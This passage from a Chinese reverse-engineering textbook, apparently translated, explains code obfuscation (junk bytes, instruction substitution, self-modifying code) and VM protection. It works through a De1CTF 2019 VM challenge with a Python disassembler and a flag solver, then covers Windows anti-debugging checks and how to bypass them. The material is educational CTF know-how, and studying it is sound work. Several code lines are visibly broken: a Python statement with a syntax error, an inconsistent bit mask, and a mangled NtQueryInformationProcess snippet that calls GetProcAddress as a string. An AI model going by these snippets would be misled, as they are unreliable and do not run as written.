另一种干扰静态分析的常见方法是在正常指令之间插入一个特定的字节，并在该字节前添加一个跳转语句跳到该字节的末尾，以确保实际执行的指令效果保持不变。对于这个特定的字节，要求它是更长指令的第一个字节（例如，`0xE8` 是 `call` 指令的第一个字节），插入的字节称为脏字节。由于 x86 是变长指令集，如果反汇编器没有从每条指令的开头正确解析，可能会导致解析错误，甚至完全无法执行后续分析。

之前已经介绍了两种最具代表性的反汇编算法：线性扫描和递归下降。对于线性扫描反汇编工具，如 OllyDBG 和 WinDBG，我们可以简单地使用无条件跳转指令插入脏字节，因为它们只从起始地址线性地逐个向下解析。对于前面的代码片段，我们在第一条和第二条指令之间插入一条跳转指令，并添加一个字节 `0xE8`，如下所示。

```assembly
push ebp
jmp addr1
db 0xE8
addr1:
mov ebp, esp
sub esp, 0x100
```

根据线性扫描反汇编算法，当反汇编器完成解析 `jmp addr1` 指令后，它将从下一个 `0xE8` 开始解析，这是 `call` 指令的起始字节，这会导致反汇编器认为从 `0xE8` 开始的 5 个字节构成一个 `call` 指令，这将导致所有后续指令被错误解析。

对于递归下降反汇编器，如 IDA Pro，插入的 `0xE8` 字节会被直接跳过，因为递归下降反汇编算法在遇到无条件跳转时会转向跳转的目标地址递归地继续解析指令。然而，递归下降反汇编器虽然部分模拟了程序执行的控制流过程，但并没有真正运行程序。我们可以利用这一点，将上述代码修改如下。

```assembly
push ebp
jz addr1
jnz addr1
db 0xE8
addr1:
mov ebp, esp
sub esp, 0x100
```

即，用两个条件相反的条件跳转语句替换一个无条件跳转语句。由于递归下降反汇编算法无法获取程序运行的上下文，当它遇到条件跳转语句时，它会递归地反汇编 taken 分支和 non-taken 分支。显然，在反汇编 `jnz` 语句后，它不跳转的分支就是下一个地址，因此以 `0xE8` 开头的“指令”将被解析。



在实践中，为了达到更好的效果，这些跳转目标代码的顺序常常是混乱的，即“乱序”，从而实现类似于控制流混淆的效果。例如：
```
push ebp
jz addr2
jnz addr2
db 0xE8
addr3:
sub esp, 0x100
...
addr2:
mov ebp, esp
jmp addr3
```
另一种常见的静态混淆形式是指令替换，也称为“变形”。在汇编语言中，大量指令可以设法使用其他指令来执行相同或相似的功能。例如，函数调用指令 `call` 可以被另一条指令替换，例如以下指令：
```
call addr
```
这可以替换为以下代码段：
```
push return_addr
push addr
ret
```
而函数返回指令 `ret` 也可以被以下代码段替换：
```
push ecx
mov ecx, [esp+4]
add esp,8
jmp ecx
```
请注意，这种替换会破坏 `ecx` 寄存器，因此我们需要确保此时程序没有使用 `ecx`。在实践中，我们可以根据程序的上下文自由调整。在 CTF 中，挑战题目经常选择替换涉及函数调用和返回的指令，例如上面的 `call`、`ret` 等。这会导致 IDA Pro 等工具在函数地址范围和调用关系分析时出错，从而干扰静态分析。

下面给出在 CTF 中见过的两个混淆技术示例。图 5.75 使用了两个条件相反的条件跳转指令，并在其后插入了一个脏字节，从而达到干扰 IDA 静态分析的目的。图中跳转的目标地址是 `402669+1`，但 IDA 从 `402669` 开始解析指令。在这种情况下，只需在 IDA 中将 `402669` 处的内容设置为数据，然后将 `402669+1` 处的内容设置为代码，即可正确解析。
![Fig. 5.75: 两个条件相反的条件跳转指令](img/506531_1_En_5_Fig75_HTML.png)

图 5.76 使用了指令替换，将一个直接向下的跳转替换为一个 `call` 指令加上一个栈指针恢复操作。由于 `call` 指令会将下一条指令的 EIP 压入栈中，因此使用 `add esp, 4` 指令来恢复栈指针。在这种情况下，我们需要先将指令改回直接向下的跳转，然后在 IDA 中重新定义函数的地址范围，才能得到正确的结果。
![Fig. 5.76: 指令替换](img/506531_1_En_5_Fig76_HTML.png)

另一种常见的防御静态分析的方法是自修改代码（SMC），这是一种程序在运行时修改自身代码的手段，使得真正的代码不会出现在静态分析中，从而增加逆向工程的难度。SMC 在 CTF 中经常可以看到，一些壳程序也使用 SMC。通常，需要进行 SMC 的代码在 IDA 等工具中会被识别为数据。此外，有时存在将数据地址视为函数指针并进行函数调用的操作，参见图 5.77 和图 5.78。
![Fig. 5.77: SMC 代码](img/506531_1_En_5_Fig77_HTML.png)

![Fig. 5.78: SMC 代码](img/506531_1_En_5_Fig78_HTML.png)

针对这种情况有两种基本解决方案：（1）静态分析自修改过程。自己实现 SMC 过程，获取要执行的真实代码，并将数据修补为真实代码，然后就可以继续进行静态分析；（2）使用动态分析方法。在代码已经解密的某个位置设置断点，然后使用调试器跟踪代码的真实执行，或者转储解密后的代码并将其发送到 IDA 进行进一步的静态分析。

### 5.5.2 加密

第 5.3 节介绍了壳的概念，并解释了压缩壳的基本脱壳方法。本节简要介绍加密壳的思路，并讨论 CTF 中常见的虚拟机保护挑战的解决方法。

加密壳对二进制程序执行的加密通常可分为数据加密、代码加密和算法加密。数据加密通常指对程序中现有数据进行加密的过程，通常在适当的时间（例如，通过在所有引用数据的地方放置数据解密逻辑）进行解密。类似地，代码加密通常指对程序代码段中的指令进行加密和转换的过程，通常在需要执行实际代码时进行解密（此过程使用 SMC）。例如，一些商业程序会使用加密算法对其高级功能进行加密。只有使用正确的许可证密钥解密后，才能访问这些高级功能。

CTF 中更常见的加密技术是算法加密。算法加密更侧重于算法的混淆。最常见的方法是虚拟机（VM）保护。VM 保护最早用于加密壳，是某些壳提供的最强保护，其中最具代表性的是虚拟机壳 VMProtect，它不仅提供常规的数据加密、代码加密和其他反调试功能，还在汇编级别虚拟化某些程序逻辑。虚拟机壳是一种程序，它将指定代码段内的所有汇编指令转换为一组由壳设计者编写的指令（称为 VM 字节码）。这些字节码将由虚拟机执行器（VM CPU）模拟执行。请注意，这与虚拟机程序（例如 VMWare）的概念不同，后者是一个更大的程序，旨在虚拟化一整套硬件环境以支持操作系统和其他软件的运行。虚拟机壳是一个小得多的程序，旨在尽可能混淆、掩盖和隐藏原始程序代码和算法逻辑。

基于 VM 保护的加密壳的发展导致了极其复杂的混淆，逆向工程师恢复受保护的算法变得极其困难和耗时。在 CTF 中，我们经常看到的 VM 实际上是简化的、抽象的，并且通常不会虚拟化 x86 或 x64 等真实 CPU 上的汇编指令。通常，挑战设计者会为程序中使用的算法设计一个简化的指令集。例如，凯撒密码的实现可能需要加法和取模运算，因此可以设计一个包含加法和取模指令的指令集。然后使用自设计指令集中的指令实现密码，将其编译为指令集的虚拟机代码（VM 字节码），最后将字节码传递给 VM 执行器函数执行。要逆向工程这种保护方法，我们可以首先逆向工程其虚拟 CPU 执行函数，恢复虚拟架构的指令集，然后编写反汇编器来反汇编虚拟字节码，最后根据反汇编结果分析挑战的真实算法以获取 flag。



以下是关于如何解决 De1CTF 2019 中 `signal_vm_de1ta` RE 挑战的一个示例。该挑战是一个 Linux 可执行程序，它通过信号、ptrace 等机制非常规地实现了一个虚拟机可执行功能，由于代码量较大，本节不展示其实现细节。我们需要做的是根据 ptrace 的原理理解其实现逻辑，然后还原虚拟机的指令集并获得反汇编结果。在逆向分析 ptrace 部分的逻辑后，我们可以用 Python 编写如下反汇编脚本。

```python
def run_disasm():
    def byte(ip, n): return code[ip+n]
    def dword(ip): return code[ip] + code[ip+1]*0x100 + \
                        code[ip+2]*0x10000 + code[ip+3]*0x1000000
    code = [204, 1, 7, 0, 0, 0, 0, 204, 1, 8, 1, 0, 0, 0, 0, 0, 0, 0 ...] ]
    disasm = ''
    vip = 0
    while vip < len(code):
        v11 = 0
        cur_ip = vip
        if byte(cur_ip, 0) == 0xcc: # case 0x5
            if byte(cur_ip, 1) == 1:
                v11 = dword(cur_ip+3)
                vip += 7
            else:
                v11 = byte(cur_ip, 3)
                vip += 4
            if byte(cur_ip, 1) == 1:
                disasm += ('label_%d:\t' % cur_ip) + 'reg[%d] = %d;\n' % (byte(cur_ip, 2), v11)
            elif byte(cur_ip, 1) > 1:
                if byte(cur_ip, 1) == 2:
                    disasm += ('label_%d:\t' % cur_ip) + 'reg[%d]=mem[reg[%d]];\n' % (byte(cur_ip,2), v11)
                elif byte(cur_ip, 1) == 0x20:
                    disasm += ('label_%d:\t' % cur_ip) + 'mem[reg[%d]] = reg[%d];\n' % (byte(cur_ip, 2), v11)
                elif byte(cur_ip, 1) == 0:
                    disasm += ('label_%d:\t' % cur_ip) + 'reg[%d] = reg[%d];\n' % (byte(cur_ip, 2), v11)
            continue
        if byte(cur_ip, 0) == 6: # case 0x4
            v10 = byte(cur_ip, 2)
            v14 = 'reg[%d]' % byte(cur_ip, 3)
            if v10 == 1:
                vip += 8
                v11 = dword(cur_ip + 4)
            elif v10 == 0:
                vip += 5
                v11 = 'reg[%d]' % byte(cur_ip, 4)
            v10 = byte(cur_ip, 1)
            if v10 == 0:
                v14 += ' += ' += ' + str(v11)
            elif v10 == 1:
                v14 += ' -= ' + str(v11)
            elif v10 == 2:
                v14 += ' *= ' + str(v11)
            elif v10 == 3:
                v14 += ' /= ' + str(v11)
            elif v10 == 4:
                v14 += ' %= ' + str(v11)
            elif v10 == 5:
                v14 += ' |= ' + str(v11)
            elif v10 == 6:
                v14 += ' &= ' + str(v11)
            elif v10 == 7:
                v14 += ' ^= ' + str(v11)
            elif v10 == 8:
                v14 += ' <<= ' + str(v11)
            elif v10 == 9:
                v14 += ' >>= ' + str(v11)
            disasm += ('label_%d:\t' % cur_ip) + v14 + ';\n'
            continue
        if byte(cur_ip, 2) == 0xf6 and byte(cur_ip, 3) == 0xf8: # case 0x8
            if byte(cur_ip, 4) == 1:
                v11 = dword(cur_ip+6)
                v6 = 'reg[%d] - %d' % (byte(cur_ip, 5), v11)
                disasm += ('label_%d:\t' % cur_ip) + 'g_cmp_result = %s;\n' % v6
                vip += 10
            elif byte(cur_ip, 4) == 0:
                v11 = byte(cur_ip, 6)
                v6 = 'reg[%d] - reg[%d]' % (byte(cur_ip, 5), v11)
                disasm += ('label_%d:\t' % cur_ip) + 'g_cmp_result = %s;\n' % v6
                vip += 7
            continue
        if byte(cur_ip, 0) == 0 and byte(cur_ip, 1) == 0: # case 0xb
            arg = dword(cur_ip+3)
            vip += 7
            if byte(cur_ip, 2) == 0:
                disasm += ('label_%d:\t' % cur_ip) + 'goto label_%d;\n' % ((cur_ip + arg) & 0xffffffffff)
            elif byte(cur_ip, 2) == 1:
                disasm += ('label_%d:\t' % cur_ip) + \
                          'if (g_cmp_result==0) goto label_%d;\n' % ((cur_ip + arg) & 0xffffffff)
            elif byte(cur_ip, 2) == 2:
                disasm += ('label_%d:\t' % cur_ip) + \
                          'if (g_cmp_result!=0) goto label_%d;\n' % ((cur_ip + arg) & 0xffffffff)
            elif byte(cur_ip, 2) == 3:
                disasm += ('label_%d:\t' % cur_ip) + \
                          'if (g_cmp_result>0) goto label_%d;\n' % ((cur_ip + arg) & 0xffffffff)
            elif byte(cur_ip, 2) == 4:
                disasm += ('label_%d:\t' % cur_ip) + \
                          'if (g_cmp_result>=0) goto label_%d;\n' % ((cur_ip + arg) & 0xffffffff)
            elif byte(cur_ip, 2) == 5:
                disasm += ('label_%d:\t' % cur_ip) + \
                          'if (g_cmp_result<0) goto label_%d;\n' % ((cur_ip + arg) & 0xffffffff)
            elif byte(cur_ip, 2) == 6:
                disasm += ('label_%d:\t' % cur_ip) + \
                          'if (g_cmp_result<=0) goto label_%d;\n' % ((cur_ip + arg) & 0xffffffff)
            continue
        if byte(cur_ip, 0) == 195:
            disasm += ('label_%d:\t' % cur_ip) + 'return;\n'
            vip += 1
            break
        if byte(cur_ip, 0) == 144:
            disasm += ('label_%d:\t' % cur_ip) + 'nop;\n'
            vip += 1
            continue
        print('unknown opcode')
        exit()
    print(disasm)

if __name__ == '__main__':
    run_disasm()
```

该脚本还原了挑战中虚拟机执行器函数（通过信号和 ptrace 实现）的逻辑，使我们能够解析虚拟机字节码并将其反汇编为更易读的形式。运行该脚本，我们可以得到以下输出。

```
label_0: reg[7] = 0;
label_7: reg[8] = 1;
label_14: goto label_605;
label_21: reg[4] = 0;
label_28: reg[5] = 0;
label_35: reg[6] = 0;
label_42: reg[3] = 0;
label_49: goto label_244;
label_56: reg[0] = reg[4];
label_60: reg[0] += 1;
label_68: reg[0] *= reg[4];
label_73: reg[0] >>= 1;
label_81: reg[2] = reg[0];
label_85: reg[0] = reg[5];
label_89: reg[0] += reg[2];
label_94: reg[2] = reg[0];
label_98: reg[0] = 384;
label_105: reg[0] += reg[2];
label_110: reg[1] = mem[reg[0]];
label_114: reg[0] = reg[3];
label_118: reg[2] = reg[0];
label_122: reg[0] = 128;
label_129: reg[0] += reg[2];
label_134: mem[reg[0]] = reg[1];
label_138: reg[0] = reg[3];
label_142: reg[2] = reg[0];
label_146: reg[0] = 128;
label_153: reg[0] += reg[2];
label_158: reg[0] = mem[reg[0]];
label_162: reg[0] = reg[0];
label_166: reg[6] += reg[0];
label_171: reg[0] = 101;
label_178: reg[0] -= reg[3];
label_183: reg[2] = reg[0];
label_187: reg[0] = 0;
label_194: reg[0] += reg[2];
label_199: reg[0] = mem[reg[0]];
label_203: g_cmp_result = reg[0] - 49;
label_213: if (g_cmp_result!=0) goto label_228;
label_220: reg[5] += 1;
label_228: reg[4] += 1;
label_236: reg[3] += 1;
label_244: g_cmp_result = reg[3] - 99;
label_254: if (g_cmp_result<=0) goto label_56;
label_261: reg[0] = reg[6];
label_265: g_cmp_result = reg[0] - reg[7];
label_272: if (g_cmp_result<=0) goto label_374;
label_279: reg[0] = reg[6];
label_283: reg[7] = reg[0];
label_287: reg[3] = 0;
label_294: goto label_357;
label_301: reg[0] = reg[3];
label_305: reg[2] = reg[0];
label_309: reg[0] = 128;
label_316: reg[0] += reg[2];
label_321: reg[1] = mem[reg[0]];
label_325: reg[0] = reg[3];
label_329: reg[2] = reg[0];
label_333: reg[0] = 256;
label_340: reg[0] += reg[2];
label_345: mem[reg[0]] = reg[1];
label_349: reg[3] += 1;
label_357: g_cmp_result = reg[3] - 99;
label_367: if (g_cmp_result<=0) goto label_301;
label_374: reg[8] = 1;
label_381: reg[3] = 101;
label_388: goto label_588;
label_395: reg[0] = reg[3];
label_399: reg[2] = reg[0];
label_403: reg[0] = 0;
label_410: reg[0] += reg[2];
label_415: reg[0] = mem[reg[0]];
label_419: g_cmp_result = reg[0] - 48;
label_429: if (g_cmp_result!=0) goto label_515;
label_436: reg[0] = reg[3];
label_440: reg[2] = reg[0];
label_444: reg[0] = 0;
label_451: reg[0] += reg[2];
label_456: reg[0] = mem[reg[0]];
label_460: reg[2] = reg[0];
label_464: reg[0] = reg[8];
label_468: reg[0] ^= reg[2];
label_473: reg[1] = reg[0];
label_477: reg[0] = reg[3];
label_481: reg[2] = reg[0];
label_485: reg[0] = 0;
label_492: reg[0] += reg[2];
label_497: mem[reg[0]] = reg[1];
label_501: reg[8] = 0;
label_508: goto label_580;
label_515: reg[0] = reg[3];
label_519: reg[2] = reg[0];
label_523: reg[0] = 0;
label_530: reg[0] += reg[2];
label_535: reg[0] = mem[reg[0]];
label_539: reg[2] = reg[0];
label_543: reg[0] = reg[8];
label_547: reg[0] ^= reg[2];
label_552: reg[1] = reg[0];
label_556: reg[0] = reg[3];
label_560: reg[2] = reg[0];
label_564: reg[0] = 0;
label_571: reg[0] += reg[2];
label_576: mem[reg[0]] = reg[1];
label_580: reg[3] -= 1;
label_588: g_cmp_result = reg[8] - 1;
label_598: if (g_cmp_result==0) goto label_395;
label_605: reg[0] = 1;
label_612: reg[0] = mem[reg[0]];
label_616: g_cmp_result = reg[0] - 48;
label_626: if (g_cmp_result==0) goto label_21;
label_633: return;
```

然后，我们可以根据反汇编器的结果分析程序的解题思路。然而，考虑到汇编指令数量众多，这仍然不是一项简单的任务。读者可能已经注意到，在编写反汇编器时，输出格式被特意转换成了类似 C 语言的语法。这是因为我们将使用现代编译器来“反编译”这些语句，而现代编译器提供了强大的优化技术。



我们可以进一步将反汇编结果整理成以下 C 编译器可识别的有效格式。

```c
#include <stdio.h>
// 从标题中提取
char mem[5434] = {48, 48, 48, 48, 48, 48, 48, 48, 48, 48, ...};
void main_logic() {
    int g_cmp_result;
    int reg[9] = {0};
    label_0:
    reg[7] = 0;
    label_7:
    reg[8] = 1;
    label_14:
    goto label_605;
    label_21:
    reg[4] = 0;
    label_28:
    reg[5] = 0;
    label_35:
    reg[6] = 0;
    // 此处省略部分代码。
    label_605:
    reg[0] = 1;
    label_612:
    reg[0] = mem[reg[0]];
    label_616:
    g_cmp_result = reg[0] - 48;
    label_626:
    if (g_cmp_result == 0) goto label_21;
    label_633:
    return;
}
int main() {
    main_logic();
    return 0;
}
```

选择一个 C 编译器（例如 MSVC），配置优化选项，将上述代码编译为可执行程序，然后使用 IDA 的 HexRays 插件反编译`main_logic()`函数，即可得到以下伪代码（部分变量已重命名）。

```c
void sub_401000()
{
    int v0; // ecx
    int v1; // esi
    int new_sum; // ebx
    int idx; // edx
    int v4; // edi
    char v5; // cl
    int v6; // ecx
    int v7; // ecx
    int v8; // edx
    char v9; // al
    int sum; // [esp+4h] [ebp-4h]

    sum = 0;
    while (current_path_1 == '0')
    {
        v0 = 0;
        v1 = 0;
        new_sum = 0;
        idx = 0;
        do
        {
            v4 = v0 + 1;
            v5 = characters[(((v0 + 1) * v0) >> 1) + v1];
            current_solution[idx] = v5;
            new_sum += v5;
            if (current_path_2[-idx + 99] == '1')
                ++v1;
            v0 = v4;
            ++idx;
        } while (idx - 99 <= 0);
        if (new_sum - sum > 0)
        {
            v6 = 0;
            do
            {
                solution[v6] = current_solution[v6];
                ++v6;
            } while (v6 - 99 <= 0);
            sum = new_sum;
        }
        v7 = 1;
        v8 = 101;
        do
        {
            v9 = current_path_0[v8];
            if (v9 == '0')
            {
                current_path_0[v8] = v7 ^ '0';
                v7 = 0;
            }
            else
            {
                current_path_0[v8] = v7 ^ v9;
            }
            --v8;
        } while (v7 == 1);
    }
}
```

算法逻辑现在清晰可见。编译器已经帮助我们完美地优化了它。程序内置了一个字符数组。观察生成 flag 的算法，可以看出该数组的结构应该是一个如下所示的三角形。

```
~tDrC$5i!=%NaqlXz]n4_kuKg^d97Ngl-fGo)zrYe,iU0IbU~YB:$S=>Pi:i-ux*iP¬0oxs(|&@N……
```

生成 flag 的算法从三角形的顶点（第一个字符）开始，穷举寻找一条和最大的路径到底部。这是一个简单的经典问题，可以使用动态规划来解决。

```python
def solve():
    def get_pos(x, y):
        return x*(x+1)//2+y

    def max(x, y):
        return x if x > y else y

    # 字符集
    tbl = [126, 116, 68, 114, 67, 36, 53, 105, 33, 61, 37, 78, 97, 113, …]
    dp = [0] * 5050
    dp[0] = tbl[0]
    for i in range(1, 100):
        dp[get_pos(i, i)] = dp[get_pos(i-1, i-1)] + tbl[get_pos(i, i)]
        dp[get_pos(i, 0)] = dp[get_pos(i-1, 0)] + tbl[get_pos(i, 0)]
    for i in range(2, 100):
        for j in range(1, i):
            dp[get_pos(i, j)] = max(dp[get_pos(i-1, j)], dp[get_pos(i-1, j-1)]) + tbl[get_pos(i, j)]
    m = 0
    idx = 0
    for i in range(100):
        if dp[get_pos(99, i)] >= m:
            m = dp[get_pos(99, i)]
            idx = i
    flag = ''
    for i in range(99, 0, -1):
        flag = chr(tbl[get_pos(i, idx)]) + flag
        if dp[get_pos(i-1, idx-1)] > dp[get_pos(i-1, idx)]:
            idx -= 1
    flag = chr(tbl[0]) + flag
    print(flag)

if __name__ == '__main__':
    solve()
```

在 Python 中运行解题脚本，我们可以得到以下输出。

```
signal_vm_2> python .\dp.py
~triangle~is~a~polygon~
de1ctf{no~n33d~70~c4lcul473~3v3ry~p47h}
with~three~edges~and~three~vertices~~~
```

这就是这个 VM 逆向工程问题的解决方案。请注意，并非 CTF 中的所有 VM 挑战都需要这种方法。对于那些虚拟字节码数量少、VM 执行器逻辑简单的挑战，一种极其高效的方法是在调试过程中跟踪和记录正在运行的指令（通常称为“日志记录”）。我们可以使用 IDAPython、GDB 脚本或各种 Hook 框架来实现这一点。这种方法不需要完全逆向 VM 执行器。虽然它不能完全恢复验证逻辑，但它确实让我们得以一窥部分运行逻辑。经验丰富的逆向工程师随后可以推断出完整的逻辑，从而快速解决挑战。因此，在实际比赛中，我们需要灵活应对各种情况，找到解决问题的最佳途径。

### 5.5.3 反调试

反调试是一种极其常见的软件保护方法，在 CTF 和实际生产环境中都是如此。众所周知，调试过程通常是逆向工程程序所必需的。反调试是指在程序代码中使用多种反调试技术，干扰对运行进程的调试和分析。

存在许多反调试技术，其中一些基于被调试进程与未被调试进程状态之间的微小差异。例如，在 Windows 中，被调试进程的进程环境块（PEB）的`BeingDebugged`字段被设置为`True`，从而产生了`IsDebuggerPresent()` API，用于检测进程当前是否正在被调试。一些反调试技术巧妙地利用了调试器的实现机制，例如普通调试器通过修改内存来实现软件断点（例如，将指令的起始字节设置为`0xCC INT 3`，然后监听`EXCEPTION_BREAKPOINT`异常），从而导致了基于内存校验和的断点检测方法。一些反调试方法使用操作系统提供的 API 特性，例如在 Linux 下调用`ptrace(PTRACE_TRACEME)`，这会将当前进程置于其父进程的跟踪（调试）状态，并且根据规则，其他调试器无法调试当前进程。

还有更多更复杂的反调试技术，它们并非不可破解。对于上述提到的反调试技术，如果我们理解它们的工作原理，就可以轻松绕过它们，从而降低后续逆向工程过程的复杂性。

以下是一些常见的反调试技术及其绕过方法，以 Windows 应用程序为例。

#### 1. Windows API

Windows 操作系统提供了许多用于检测进程状态的 API。通过调用这些 API，程序可以检测它当前是否正在被调试。

##### (1) `IsDebuggerPresent()`

```c
bool CheckDebug1() {
    BOOL ret;
    ret = IsDebuggerPresent();
    return ret;
}
```

##### (2) `CheckRemoteDebuggerPresent()`

```c
bool CheckDebug2() {
    BOOL ret;
    CheckRemoteDebuggerPresent(GetCurrentProcess(), &ret);
    return ret;
}
```

##### (3) `NtQueryInformationProcess()`




typedef NTSTATUS(WINAPI* `NtQueryInformationProcessPtr`)(`HANDLE` processHandle, `PROCESSINFOCLASS` processInformationClass, `PVOID` processInformation, `ULONG` processInformationLength, `PULONG` returnLength);

bool `CheckDebug3()` {
    int debugPort = 0;
    `HMODULE` hModule = `LoadLibrary`(L"Ntdll.dll");
    `NtQueryInformationProcessPtr` NtQueryInformationProcess = (`NtQueryInformationProcessPtr`)"GetProcAddress"(hModule, "NtQueryInformationProcess");
    NtQueryInformationProcess(`GetCurrentProcess()`, (`PROCESSINFOCLASS`)0x7, &debugPort, sizeof(debugPort), NULL);
    return debugPort != 0;
}

这些检测方法中的每一种都基于不同的原理。绕过它们最简单、最有效的方法是 Hook 对应的 API。例如，对于`CheckDebug1`，`IsDebuggerPresent`实际上返回的是`PEB`结构中`BeingDebugged`字段的值。因此，我们可以编写一个 Hook 函数，强制该 API 始终返回`False`。对于`CheckDebug3`，我们也可以编写一个 Hook 函数来 Hook `NtQueryInformationProcess`，当第二个参数为`0x7`时，强制将第三个参数置零并返回。业界已经有一些优秀的工具可以帮助我们自动 Hook 这类 API，并绕过大部分反调试技术，例如一个强大的用户级反反调试工具`ScyllaHide`（https://github.com/x64dbg/ScyllaHide），它可以作为`OllyDbg`、`x64dbg`、`IDA`等常用工具的插件，也支持独立运行。该工具的最新版本能够绕过`VMProtect 3.x`的反调试机制。感兴趣的读者可以自行探索。

##### 2. 断点检测

通常，调试中常用的两种断点类型是软件断点和硬件断点。软件断点通常通过修改内存来实现（注意它们与内存断点不同），这类断点的存在可以通过检测内存（代码所在的内存）是否被修改来发现。例如，为了保护一个使用了断点检测的经典 MFC CrackMe 程序，我们可以这样做。（程序的验证逻辑位于`OnBnClickedButton1`函数中。）

```cpp
DWORD addr3;
int sum = 0;

void CALLBACK TimerProc(HWND hWnd, // 调用 SetTimer 的 CWnd 句柄
    UINT nMsg, // WM_TIMER
    UINT_PTR nIDEvent, // 定时器标识
    DWORD dwTime // 系统时间
) {
    DWORD pid;
    GetWindowThreadProcessId(hWnd, &pid);
    HANDLE handle = OpenProcess(PROCESS_ALL_ACCESS, false, pid);

    // 使用自编写的 MyGetProcAddress 以避免因高版本兼容性问题导致获取到错误的函数地址。
    DWORD addr1 = MyGetProcAddress(GetModuleHandleA(("User32.dll")), "MessageBoxW");
    DWORD addr2 = MyGetProcAddress(GetModuleHandleA("User32.dll"), "GetWindowTextW");

    #define CHECK_SIZE 200
    char buf1, buf2;
    char buf3[CHECK_SIZE] = {0};
    SIZE_T size;

    // MessageBoxW 首字节
    ReadProcessMemory(handle, (LPCVOID)addr1, &buf1, 1, &size);
    // GetWindowTextW 首字节
    ReadProcessMemory(handle, (LPCVOID)addr2, &buf2, 1, &size);

    // 从 OnBnClickedButton1 函数中提取 200 字节。
    ReadProcessMemory(handle, (LPCVOID)addr3, &buf3, CHECK_SIZE, &size);

    int currentSum = 0;
    for (int i = 0; i < CHECK_SIZE; i++) {
        currentSum += buf3[i];
    }

    if (sum) { // 全局变量
        if (currentSum != sum) {
            TerminateProcess(handle, 1); // 校验和不正确，退出程序。
        }
    } else {
        sum = currentSum;
    }

    if ((byte)buf1 == 0xcc || (byte)buf2 == 0xcc) {
        TerminateProcess(handle, 1); // 检测到 INT 3 断点，退出程序。
    }

    CloseHandle(handle);
}

// 程序初始化代码...
addr3 = (DWORD)pointer_cast<void*>(&CMFCApplication1Dlg::OnBnClickedButton1);
SetTimer(1, 100, TimerProc);
//...
```

这段代码将检测在`OnBnClickedButton1`函数前 200 字节内设置的软件断点，以及在`MessageBoxW`（弹出消息框）和`GetWindowTextW`（获取用户输入）API 入口处设置的软件断点，并在检测到时调用`TerminateProcess`退出程序。代码使用了自编写的`MyGetProcAddress`，这实际上是低版本的函数。因为高版本中的实现考虑了兼容性问题，返回的地址不再是我们在调试器中看到的真实 API 入口点。

要绕过这种检测，我们可以对程序进行逆向工程，找到相应的检测逻辑并移除它。当对断点的需求较低时，我们也可以尝试使用硬件断点进行调试。

对于 x86 架构，硬件断点是通过设置调试寄存器（`DR0`到`DR7`）来实现的。当我们需要使用硬件断点时，需要将断点地址设置到`DR0-DR3`（因此最多只支持 4 个硬件断点），并将一些控制属性设置到`DR7`。

```cpp
#include <stdio.h>
#include <Windows.h>

bool CheckHWBP() {
    CONTEXT ctx = {};
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
    if (GetThreadContext(GetCurrentThread(), &ctx)) {
        return ctx.Dr0 != 0 || ctx.Dr1 != 0 || ctx.Dr2 != 0 || ctx.Dr3 != 0;
    }
    return false;
}

int main() {
    /*...一些代码...*/
    if (CheckHWBP()) {
        printf("检测到硬件断点！\n");
        exit(0);
    }
    /*...其他一些代码...*/
    return 0;
}
```

编译此代码，使用`x64dbg`调试`main`函数，并在程序开始检测前设置一个硬件断点。我们可以看到程序成功检测到了这个硬件断点的存在，参见图 5.79。

![检测到硬件断点](img/506531_1_En_5_Fig79_HTML.png)

图 5.79 检测到硬件断点

由于这种检测机制也依赖于系统 API（`GetThreadContext`），我们可以使用 Hook 来绕过它。基于类似的原理，前面提到的工具`ScyllaHide`提供了一个`DRx Protection`选项来对抗硬件断点检测。

##### 3. 时间间隔检测

当我们通过单步执行指令进行调试时，指令运行所花费的时间与未单步执行时相比会有很大差异。基于这个原理，很容易编写反调试代码，但这种反调试方法过于明显，通常用处不大，而且很容易绕过。例如，x86 CPU 中有一个名为`TSC`（时间戳计数器）的 64 位寄存器。CPU 对每个时钟周期进行计数并保存到`TSC`中。`RDTSC`指令用于将`TSC`的值读入`EDX:EAX`寄存器，因此可以使用`RDTSC`指令进行时间间隔检测。通常，要实现这种反调试，我们只需要检测`TSC`低 32 位（即`EAX`）的变化。当程序没有检测变化的下限时，我们只需将程序中所有相关的`RDTSC`（`0F 31`）指令替换为`XOR EAX, EAX`（`33 C0`）指令，即可绕过这种检测机制。

##### 4. 基于异常的反调试




在 Windows 中，如果一个进程正被另一个进程调试，异常首先由其调试器处理；否则，它们将直接由进程中注册的 SEH（结构化异常处理）函数处理。SEH 是一种机制，当线程中发生异常时，它会使操作系统调用用户定义的回调函数。因此，我们可以编写代码故意抛出异常（例如执行非法指令或访问非法内存等），然后尝试在我们注册的 SEH 处理函数中捕获该异常以进行处理。SEH 处理程序（回调函数）具有以下形式。

```c
typedef
_IRQL_requires_same_
_Function_class_(EXCEPTION_ROUTINE)
EXCEPTION_DISPOSITION
NTAPI
EXCEPTION_ROUTINE (
    _Inout_ struct _EXCEPTION_RECORD *ExceptionRecord,
    _In_ PVOID EstablisherFrame,
    _Inout_ struct _CONTEXT *ContextRecord,
    _In_ PVOID DispatcherContext
    );

typedef EXCEPTION_ROUTINE *PEXCEPTION_ROUTINE;
```

它包含大量有用的信息，包括异常发生时线程上下文状态中的所有信息（例如通用寄存器、段选择器、IP 寄存器等），这些信息可用于轻松控制异常处理。例如，如果需要在异常发生时将 `EIP` 的值增加 1 以继续执行，可以使用以下回调函数。

```c
EXCEPTION_DISPOSITION Handler(
    PEXCEPTION_RECORD ExceptionRecord,
    PVOID EstablisherFrame,
    PCONTEXT ContextRecord,
    PVOID DispatcherContext
    ) {
    ContextRecord->Eip += 1;
    return ExceptionContinueExecution;
}
```

此函数返回 `ExceptionContinueExecution`，告诉操作系统恢复执行引发异常的线程。当回调函数未能处理相应的异常时，它需要返回 `ExceptionContinueSearch`，告诉操作系统继续寻找下一个回调函数。如果没有下一个回调函数，操作系统将根据注册表中设置的某个值来决定是终止应用程序还是调用调试器附加到进程。

我们如何注册 SEH 回调函数？原则上，我们可以简单地将要注册的函数添加到 SEH 链中，其元素具有以下结构。

```c
typedef struct _EXCEPTION_REGISTRATION_RECORD {
    struct _EXCEPTION_REGISTRATION_RECORD *Next;
    PEXCEPTION_ROUTINE Handler;
} EXCEPTION_REGISTRATION_RECORD;
```

`Next` 是指向链中下一项的指针，`Handler` 是指向相应回调函数的指针。在 32 位汇编代码中，我们经常看到以下操作，用于在栈上构造一个 `EXCEPTION_REGISTRATION_RECORD` 结构。

```assembly
PUSH handler
PUSH FS:[0]
```

